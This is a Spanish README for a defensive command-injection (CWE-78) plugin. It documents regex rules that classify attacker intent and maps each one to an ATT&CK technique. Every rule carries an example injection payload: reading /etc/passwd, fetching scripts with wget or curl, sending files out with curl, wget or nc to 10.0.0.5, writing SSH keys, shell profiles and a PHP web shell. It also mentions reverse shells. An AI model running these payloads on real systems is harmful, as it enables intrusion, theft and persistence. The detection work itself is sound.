# complementos/cwe78/

Complemento **CWE-78** (inyección de comandos del sistema operativo). Primer caso de uso del framework Umbra: reglas de metacaracteres, catálogo de intenciones y plantillas de intérprete de comandos simulado.

## Responsabilidades

El complemento implementa la lógica específica de CWE-78 y se integra con el núcleo mediante el contrato definido en [ADR-002](../../docs/adr/ADR-002-contrato-complementos.md).

El motor y el catálogo se encuentran en `src/cwe78/`. El detector utiliza el contrato común para solicitar análisis y verificar los veredictos, sin importar directamente el motor de CWE-78.

## Catálogo v0 de intenciones (Sprint 1)

`src/cwe78/catalogo.json` contiene el **catálogo v0** que exige el criterio C3 de la [definición de cierre del Sprint 1](../../docs/sprint-1/cierre.md).

- **Es provisional y no evaluativo.** No sustituye el conjunto de datos del Sprint 2 (≥ 200 cargas con doble etiquetado) ni el clasificador supervisado del Sprint 5. Sus reglas no se han medido contra ningún conjunto de datos.
- **Se redactó a partir de las fuentes y antes de ejecutar commix**, para no ajustarlo a la herramienta de la demostración (C8).
- **Cada expresión es una heurística propia del equipo.** La técnica de MITRE ATT&CK que se cita es su fundamento conceptual: ATT&CK describe la técnica, no valida la expresión.
- Se mantiene la intención **`desconocida`** cuando no hay evidencia suficiente.

### Fuentes

| Fuente | Versión | Uso |
|---|---|---|
| MITRE ATT&CK Enterprise | **v20.1** (publicada el 5 nov 2026). Datos versionados: [mitre/cti, etiqueta ATT&CK-v20.1](https://github.com/mitre/cti/tree/ATT%26CK-v20.1/enterprise-attack) | Fuente principal: cada regla cita una técnica (enlaces bajo `/versions/v20/`) |
| commix, wiki «Usage» | revisión [`ef5b376`](https://github.com/commixproject/commix/wiki/Usage/ef5b376b98303963f34c8fe927963dd57c97fcfb) | Solo apoyo: confirma qué categorías de acciones automatiza una herramienta de inyección (enumeración, lectura y escritura de archivos). No se copian sus órdenes |

**Terminología:** la intención `reconocimiento` corresponde a la táctica **Discovery (TA0007)** de ATT&CK, es decir, la exploración del sistema ya comprometido. No corresponde a Reconnaissance (TA0043), que es previa al compromiso.

### Principios de redacción

1. Las reglas de **órdenes** exigen que la orden esté al **inicio del segmento** (se admiten `sudo` y una ruta, como `/usr/bin/`). Así, `echo id` o `echo sshpass` no cuentan: mencionar una palabra no es ejecutarla.
2. En **todas** las reglas de órdenes se excluyen las consultas de **ayuda o versión** (`--help`, `--version`, `-V`), y `crontab -l`, que es lectura. `-V` se compara distinguiendo mayúsculas (`(?-i:-V)`), porque `-v` suele ser «detallado» (`curl -v`, `ssh -v`) y no debe excluirse. No se excluye `-h`, que en varias órdenes tiene otro significado (por ejemplo, `ls -h`).
3. **Persistencia** exige escritura o modificación (`>`, `>>`, `useradd`, `systemctl enable`, `crontab` salvo `-l`).
4. **Exfiltración** exige un indicio de envío (opciones de subida de `curl` o `wget`, `nc` con entrada redirigida, `scp` de local a remoto).
5. **Descarga de herramientas** usa las utilidades que nombra T1105 (`finger` se excluye por obsoleta).
6. Lo que no encaja en las cinco intenciones se queda en `desconocida` (ver «Huecos declarados»).

### Reglas

`ejemplo` es la carga con la que la prueba `test_cada_regla_reconoce_su_ejemplo` comprueba cada regla por separado.

| Id | Intención | Expresión (Python `re`, sin distinguir mayúsculas) | ATT&CK v20.1 | Ejemplo |
|---|---|---|---|---|
| R01 | reconocimiento | `^(?:sudo\s+)?(?:\S*/)?whoami\b(?!.*\s(?:--help\|--version\|(?-i:-V))\b)` | [T1033](https://attack.mitre.org/versions/v20/techniques/T1033/) System Owner/User Discovery | `127.0.0.1;whoami` |
| R02 | reconocimiento | `^(?:sudo\s+)?(?:\S*/)?id\b(?!.*\s(?:--help\|--version\|(?-i:-V))\b)` | [T1033](https://attack.mitre.org/versions/v20/techniques/T1033/) System Owner/User Discovery | `127.0.0.1;id` |
| R03 | reconocimiento | `^(?:sudo\s+)?(?:\S*/)?uname\b(?!.*\s(?:--help\|--version\|(?-i:-V))\b)` | [T1082](https://attack.mitre.org/versions/v20/techniques/T1082/) System Information Discovery | `127.0.0.1\|uname -a` |
| R04 | reconocimiento | `^(?:sudo\s+)?(?:\S*/)?hostname\b(?!.*\s(?:--help\|--version\|(?-i:-V))\b)` | [T1082](https://attack.mitre.org/versions/v20/techniques/T1082/) System Information Discovery | `127.0.0.1;hostname` |
| R05 | reconocimiento | `^(?:sudo\s+)?(?:\S*/)?(?:cat\|head\|tail\|less\|more\|grep\|awk\|cut)\b(?!.*\s(?:--help\|--version\|(?-i:-V))\b).*/etc/(?:os-release\|issue\|lsb-release)\b` | [T1082](https://attack.mitre.org/versions/v20/techniques/T1082/) System Information Discovery | `127.0.0.1;cat /etc/os-release` |
| R06 | reconocimiento | `^(?:sudo\s+)?(?:\S*/)?(?:(?:cat\|head\|tail\|less\|more\|grep\|awk\|cut)\b(?!.*\s(?:--help\|--version\|(?-i:-V))\b).*/etc/(?:passwd\|group)\b\|getent\b(?!.*\s(?:--help\|--version\|(?-i:-V))\b)\s+(?:passwd\|group)\b)` | [T1087.001](https://attack.mitre.org/versions/v20/techniques/T1087/001/) Account Discovery: Local Account | `127.0.0.1;cat /etc/passwd` |
| R07 | reconocimiento | `^(?:sudo\s+)?(?:\S*/)?(?:ifconfig\b\|ip\s+(?:a\|addr\|address\|r\|route)\b)(?!.*\s(?:--help\|--version\|(?-i:-V))\b)` | [T1016](https://attack.mitre.org/versions/v20/techniques/T1016/) System Network Configuration Discovery | `127.0.0.1;ip addr` |
| R08 | reconocimiento | `^(?:sudo\s+)?(?:\S*/)?(?:netstat\b(?!.*\s(?:--help\|--version\|(?-i:-V))\b)\|ss\b(?!.*\s(?:--help\|--version\|(?-i:-V))\b)\s+-[a-z]+)` | [T1049](https://attack.mitre.org/versions/v20/techniques/T1049/) System Network Connections Discovery | `127.0.0.1;netstat -an` |
| R09 | reconocimiento | `^(?:sudo\s+)?(?:\S*/)?ps\s+(?:aux\|-ef\|-e)\b(?!.*\s(?:--help\|--version\|(?-i:-V))\b)` | [T1057](https://attack.mitre.org/versions/v20/techniques/T1057/) Process Discovery | `127.0.0.1;ps aux` |
| R10 | reconocimiento | `^(?:sudo\s+)?(?:\S*/)?(?:ls\b\|pwd\b\|find\s+/)(?!.*\s(?:--help\|--version\|(?-i:-V))\b)` | [T1083](https://attack.mitre.org/versions/v20/techniques/T1083/) File and Directory Discovery | `127.0.0.1;ls -la` |
| R11 | descarga_herramientas | `^(?:sudo\s+)?(?:\S*/)?wget\b(?!.*\s(?:--help\|--version\|(?-i:-V))\b)` | [T1105](https://attack.mitre.org/versions/v20/techniques/T1105/) Ingress Tool Transfer | `127.0.0.1;wget http://10.0.0.5/x.sh` |
| R12 | descarga_herramientas | `^(?:sudo\s+)?(?:\S*/)?curl\b(?!.*\s(?:--help\|--version\|(?-i:-V))\b)` | [T1105](https://attack.mitre.org/versions/v20/techniques/T1105/) Ingress Tool Transfer | `127.0.0.1;curl -o /tmp/x http://10.0.0.5/x` |
| R13 | descarga_herramientas | `^(?:sudo\s+)?(?:\S*/)?tftp\b(?!.*\s(?:--help\|--version\|(?-i:-V))\b)` | [T1105](https://attack.mitre.org/versions/v20/techniques/T1105/) Ingress Tool Transfer | `127.0.0.1;tftp 10.0.0.5` |
| R14 | descarga_herramientas | `^(?:sudo\s+)?(?:\S*/)?(?:scp\|sftp\|rsync)\b(?!.*\s(?:--help\|--version\|(?-i:-V))\b)` | [T1105](https://attack.mitre.org/versions/v20/techniques/T1105/) Ingress Tool Transfer | `127.0.0.1;scp u@10.0.0.5:/x /tmp/x` |
| R15 | persistencia | `^(?:sudo\s+)?(?:\S*/)?crontab\b(?!.*\s(?:-l\|--help\|--version\|(?-i:-V))\b)` | [T1053.003](https://attack.mitre.org/versions/v20/techniques/T1053/003/) Scheduled Task/Job: Cron | `127.0.0.1;crontab /tmp/c` |
| R16 | persistencia | `>{1,2}\s*/etc/cron` | [T1053.003](https://attack.mitre.org/versions/v20/techniques/T1053/003/) Scheduled Task/Job: Cron | `127.0.0.1;echo x >> /etc/crontab` |
| R17 | persistencia | `^(?:sudo\s+)?(?:\S*/)?(?:useradd\|adduser)\b(?!.*\s(?:--help\|--version\|(?-i:-V))\b)` | [T1136.001](https://attack.mitre.org/versions/v20/techniques/T1136/001/) Create Account: Local Account | `127.0.0.1;useradd eve` |
| R18 | persistencia | `>{1,2}\s*\S*authorized_keys` | [T1098.004](https://attack.mitre.org/versions/v20/techniques/T1098/004/) Account Manipulation: SSH Authorized Keys | `127.0.0.1;echo k >> ~/.ssh/authorized_keys` |
| R19 | persistencia | `>{1,2}\s*\S*\.(?:bashrc\|bash_profile\|profile\|zshrc)\b` | [T1546.004](https://attack.mitre.org/versions/v20/techniques/T1546/004/) Event Triggered Execution: Unix Shell Configuration Modification | `127.0.0.1;echo x >> ~/.bashrc` |
| R20 | persistencia | `^(?:sudo\s+)?(?:\S*/)?systemctl\s+enable\b(?!.*\s(?:--help\|--version\|(?-i:-V))\b)\|>{1,2}\s*/etc/systemd/system/` | [T1543.002](https://attack.mitre.org/versions/v20/techniques/T1543/002/) Create or Modify System Process: Systemd Service | `127.0.0.1;systemctl enable x` |
| R21 | persistencia | `>{1,2}\s*\S*\.(?:php\d?\|phtml)\b` | [T1505.003](https://attack.mitre.org/versions/v20/techniques/T1505/003/) Server Software Component: Web Shell | `127.0.0.1;echo x > /var/www/html/public/s.php` |
| R22 | exfiltracion | `^(?:sudo\s+)?(?:\S*/)?curl\b(?!.*\s(?:--help\|--version\|(?-i:-V))\b).*\s(?:-T\|--upload-file\|-F\|--form\|-d\|--data(?:-binary\|-raw\|-urlencode)?)\b` | [T1048](https://attack.mitre.org/versions/v20/techniques/T1048/) Exfiltration Over Alternative Protocol | `127.0.0.1;curl -T /etc/hosts http://10.0.0.5/` |
| R23 | exfiltracion | `^(?:sudo\s+)?(?:\S*/)?wget\b(?!.*\s(?:--help\|--version\|(?-i:-V))\b).*--post-(?:file\|data)\b` | [T1048](https://attack.mitre.org/versions/v20/techniques/T1048/) Exfiltration Over Alternative Protocol | `127.0.0.1;wget --post-file=/etc/hosts http://10.0.0.5/` |
| R24 | exfiltracion | `^(?:sudo\s+)?(?:\S*/)?(?:nc\|ncat\|netcat)\b(?!.*\s(?:--help\|--version\|(?-i:-V))\b).*<\s*\S+` | [T1048](https://attack.mitre.org/versions/v20/techniques/T1048/) Exfiltration Over Alternative Protocol | `127.0.0.1;nc 10.0.0.5 9 < /etc/hosts` |
| R25 | exfiltracion | `^(?:sudo\s+)?(?:\S*/)?scp\b(?!.*\s(?:--help\|--version\|(?-i:-V))\b)\s+(?:-\S+\s+)*[^\s@:]+\s+\S+@[^\s:]+:` | [T1048](https://attack.mitre.org/versions/v20/techniques/T1048/) Exfiltration Over Alternative Protocol | `127.0.0.1;scp /etc/hosts u@10.0.0.5:/tmp` |
| R26 | movimiento_lateral | `^(?:sudo\s+)?(?:\S*/)?ssh\b(?!.*\s(?:--help\|--version\|(?-i:-V))\b).*\s[\w.-]+@[\w.-]+` | [T1021.004](https://attack.mitre.org/versions/v20/techniques/T1021/004/) Remote Services: SSH | `127.0.0.1;ssh -i k root@10.0.0.7` |
| R27 | movimiento_lateral | `^(?:sudo\s+)?(?:\S*/)?sshpass\b(?!.*\s(?:--help\|--version\|(?-i:-V))\b)` | [T1021.004](https://attack.mitre.org/versions/v20/techniques/T1021/004/) Remote Services: SSH | `127.0.0.1;sshpass -p x ssh u@10.0.0.7` |

En el JSON, `palabras_clave` contiene las expresiones que usa el motor; `_reglas` y `_fuentes` guardan la trazabilidad (el motor ignora esas claves). Las pruebas fallan si una expresión no tiene su regla trazada, si una regla cita una técnica no declarada o si una técnica declarada no se usa.

### Prioridad y confianza

- Gana la intención con más coincidencias; **el empate se resuelve por la prioridad** declarada en `prioridad`: `persistencia` > `exfiltracion` > `movimiento_lateral` > `descarga_herramientas` > `reconocimiento`.
- **La confianza es una proporción heurística de coincidencias, no una probabilidad calibrada:** coincidencias de la intención ganadora entre coincidencias totales. Cada expresión cuenta como máximo una vez por segmento. Una sola coincidencia da 1,0; dos intenciones empatadas, 0,5; tres, 0,333.
- Por eso la confianza depende también de la **granularidad** de las reglas (hay 10 de reconocimiento y 2 de movimiento lateral), de sus **solapamientos** (`curl` cuenta como descarga y, con opciones de subida, también como exfiltración) y de la **segmentación** de la entrada.

### Huecos declarados (dan `desconocida`)

| Caso | Motivo |
|---|---|
| Shells inversas o de enlace (`bash -i >& /dev/tcp/…`, `nc -e`) | En ATT&CK son Execution o Command and Control, no una de las cinco intenciones |
| Lectura de `/etc/shadow` | Acceso a credenciales (Credential Access), fuera de las cinco |
| Sondas de tiempo (`sleep`) y marcadores (`echo`, `touch`) | No muestran una intención |
| `crontab -l` | Es lectura, no persistencia |
| Exfiltración por tubería (`cat f \| nc h p`) | El motor separa por `\|`; el segmento `nc h p` no muestra envío |
| `ssh` sin `usuario@` | La regla exige `usuario@host` |
| Lateral Tool Transfer (T1570) por `scp` | Sintácticamente igual a la exfiltración por `scp`; sin conocer la red no se distingue |
| Órdenes dentro de otra orden (`bash -c "id"`, `xargs`) | La regla exige la orden al inicio del segmento |
| Texto entre comillas (`echo "a;whoami"`) | El motor no interpreta comillas: un separador dentro de ellas también divide el segmento, y la orden citada puede contarse |

### Cómo añadir o cambiar una regla

1. Añadir la expresión en `palabras_clave` y su entrada en `_reglas`, con `id`, `intencion`, `tecnica` y `ejemplo`.
2. Si la técnica es nueva, declararla en `_fuentes.tecnicas`, con su enlace versionado.
3. Ejecutar `pytest`: la cobertura individual y la trazabilidad se comprueban solas.
